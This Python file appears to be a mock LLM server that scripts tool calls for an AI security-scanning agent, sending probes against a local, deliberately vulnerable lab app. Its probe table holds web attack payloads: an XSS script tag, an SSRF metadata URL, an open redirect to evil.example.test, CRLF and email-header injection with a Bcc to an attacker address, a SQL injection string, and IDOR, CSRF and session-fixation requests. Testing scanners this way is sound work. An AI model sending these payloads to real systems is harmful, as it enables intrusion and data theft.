#!/usr/bin/env python3
"""Mock LLM server driving the Claude-authored agent_core.py ReAct loop
through additional vulnerability classes, to match the coverage of the
strix-local-poc mock set (xss / ssrf / open_redirect / header_injection /
mail_header_injection / mass_assignment / account_enum / clickjacking /
deserialize).

Usage:  python3 mock_llm_server_extra.py <port> <class>

Each class scripts a short sequence of REAL http_request probes against
security-scan/sqli-lab/vulnerable_app.py; the final report_finding's evidence
is built entirely from the real tool_result messages the agent sent back
(never hard-coded) -- the same "genuineness by extraction" rule as the other
mocks here.
"""
import base64
import json
import pickle
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# A benign pickle object for the deserialize demo: it proves the endpoint
# accepts and unpickles attacker-supplied bytes (the RCE primitive) WITHOUT
# shipping an actual code-execution payload.
_BENIGN_PICKLE_B64 = base64.b64encode(
    pickle.dumps({"demo_marker": "untrusted-pickle-accepted"})).decode()

# class -> {probes: [http_request args...], title, severity}
SPECS = {
    "xss": {
        "title": "Reflected XSS in /search (q reflected unescaped)",
        "severity": "HIGH",
        "probes": [{"method": "GET", "path": "/search",
                    "params": {"q": "<script>alert('xss-poc')</script>"}}],
    },
    "ssrf": {
        "title": "SSRF in /fetch_url -> internal metadata secret",
        "severity": "CRITICAL",
        "probes": [{"method": "GET", "path": "/fetch_url",
                    "params": {"url": "http://127.0.0.1:5001/latest/meta-data/secret-key"}}],
    },
    "open_redirect": {
        "title": "Open redirect in /open_redirect (allowlist substring bypass)",
        "severity": "MEDIUM",
        "probes": [{"method": "GET", "path": "/open_redirect", "allow_redirects": False,
                    "params": {"to": "https://evil.example.test/steal?ok=https://example-safe-partner.test/docs"}}],
    },
    "header_injection": {
        "title": "HTTP response header injection in /header_inject (CRLF in next)",
        "severity": "MEDIUM",
        "probes": [{"method": "GET", "path": "/header_inject", "allow_redirects": False,
                    "params": {"next": "/\r\nX-Injected-By: claude-agent-poc"}}],
    },
    "mail_header_injection": {
        "title": "Email header injection in /contact (CRLF -> injected Bcc)",
        "severity": "HIGH",
        "probes": [{"method": "GET", "path": "/contact",
                    "params": {"to": "victim@example.com\nBcc: attacker@evil.test",
                               "subject": "hello", "body": "body text"}}],
    },
    "mass_assignment": {
        "title": "Mass assignment in /signup (is_admin bound from request)",
        "severity": "HIGH",
        "probes": [{"method": "GET", "path": "/signup",
                    "params": {"username": "mallory", "is_admin": "true"}}],
    },
    "account_enum": {
        "title": "Account enumeration via /user_exists oracle",
        "severity": "MEDIUM",
        "probes": [{"method": "GET", "path": "/user_exists", "params": {"username": "admin"}},
                   {"method": "GET", "path": "/user_exists", "params": {"username": "ghost_zzz_nope"}}],
    },
    "clickjacking": {
        "title": "Clickjacking: /dashboard lacks X-Frame-Options / CSP frame-ancestors",
        "severity": "MEDIUM",
        "probes": [{"method": "GET", "path": "/dashboard"}],
    },
    "deserialize": {
        "title": "Unsafe deserialization in /deserialize (pickle.loads on untrusted bytes)",
        "severity": "CRITICAL",
        "probes": [{"method": "POST", "path": "/deserialize", "body": _BENIGN_PICKLE_B64}],
    },
    # --- app-specific classes Strix's mock set does not cover ---
    # These need a persistent session (cookies) across probes, which
    # agent_core.py's http_request now provides.
    "second_order": {
        "title": "Second-order SQLi in /second_order_audit (payload stored at signup)",
        "severity": "CRITICAL",
        # 1) store an injection in the password field; 2) a later, innocent-looking
        #    audit of that username concatenates the stored value into SQL.
        "probes": [
            {"method": "GET", "path": "/second_order_signup",
             "params": {"username": "so_poc", "password": "' OR '1'='1"}},
            {"method": "GET", "path": "/second_order_audit", "params": {"username": "so_poc"}},
        ],
    },
    "idor": {
        "title": "IDOR/BOLA in /idor_account (object id treated as authorization)",
        "severity": "HIGH",
        # log in as alice, then read a different user's account by its id.
        "probes": [
            {"method": "GET", "path": "/idor_login", "params": {"username": "alice"}},
            {"method": "GET", "path": "/idor_account", "params": {"user_id": "2"}},
        ],
    },
    "csrf": {
        "title": "CSRF in /csrf_transfer (session cookie is the only check, no token)",
        "severity": "HIGH",
        # establish a session, then transfer with no anti-CSRF token at all.
        "probes": [
            {"method": "GET", "path": "/csrf_login"},
            {"method": "POST", "path": "/csrf_transfer", "params": {"amount": "100"}},
        ],
    },
    "fixation": {
        "title": "Session fixation in /fixation_login (attacker-chosen sid accepted)",
        "severity": "HIGH",
        # present a known sid at login; the server keeps it; whoami then
        # resolves that attacker-planted sid to the logged-in victim.
        "probes": [
            {"method": "GET", "path": "/fixation_login", "params": {"username": "alice"},
             "cookies": {"sid": "ATTACKER-FIXED-SID-0001"}},
            {"method": "GET", "path": "/fixation_whoami",
             "cookies": {"sid": "ATTACKER-FIXED-SID-0001"}},
        ],
    },
}


def build_handler(cls):
    spec = SPECS[cls]
    probes = spec["probes"]

    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt, *args):
            pass

        def do_POST(self):
            length = int(self.headers.get("content-length", 0))
            req = json.loads(self.rfile.read(length))
            messages = req.get("messages", [])
            turns = sum(1 for m in messages
                        if m.get("role") == "assistant" and m.get("tool_calls"))

            if turns < len(probes):
                message = {
                    "role": "assistant", "content": None,
                    "tool_calls": [{
                        "id": f"call_{turns + 1}", "type": "function",
                        "function": {"name": "http_request",
                                     "arguments": json.dumps(probes[turns])},
                    }],
                }
            else:
                tool_results = [m for m in messages if m.get("role") == "tool"]
                lines = []
                for probe, tm in zip(probes, tool_results):
                    try:
                        parsed = json.loads(tm.get("content", "{}"))
                        status = parsed.get("status_code")
                        body = (parsed.get("body_excerpt", "") or "")[:200]
                        hdrs = parsed.get("headers", {}) or {}
                        xfo = hdrs.get("X-Frame-Options") or hdrs.get("x-frame-options")
                        loc = hdrs.get("Location") or hdrs.get("location")
                        extra = ""
                        if cls == "clickjacking":
                            extra = f" | X-Frame-Options={xfo!r} (absent = framable)"
                        elif cls in ("open_redirect", "header_injection"):
                            inj = hdrs.get("X-Injected-By") or hdrs.get("x-injected-by")
                            extra = f" | Location={loc!r}" + (f" X-Injected-By={inj!r}" if inj else "")
                    except Exception:
                        status, body, extra = None, str(tm.get("content"))[:200], ""
                    lines.append(f"{probe.get('method')} {probe.get('path')} "
                                 f"{probe.get('params', probe.get('body', ''))} "
                                 f"-> HTTP {status}: {body!r}{extra}")
                evidence = "\n".join(lines)
                message = {
                    "role": "assistant", "content": None,
                    "tool_calls": [{
                        "id": "call_final", "type": "function",
                        "function": {"name": "report_finding", "arguments": json.dumps({
                            "title": spec["title"], "severity": spec["severity"],
                            "evidence": evidence})},
                    }],
                }

            resp = {"id": "mock-1", "object": "chat.completion",
                    "choices": [{"index": 0, "message": message, "finish_reason": "tool_calls"}]}
            data = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    return Handler


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    cls = sys.argv[2] if len(sys.argv) > 2 else "xss"
    if cls not in SPECS:
        print(f"unknown class: {cls}; known: {', '.join(SPECS)}")
        sys.exit(1)
    server = ThreadingHTTPServer(("127.0.0.1", port), build_handler(cls))
    print(f"mock_llm_server_extra[{cls}] listening on 127.0.0.1:{port}")
    server.serve_forever()
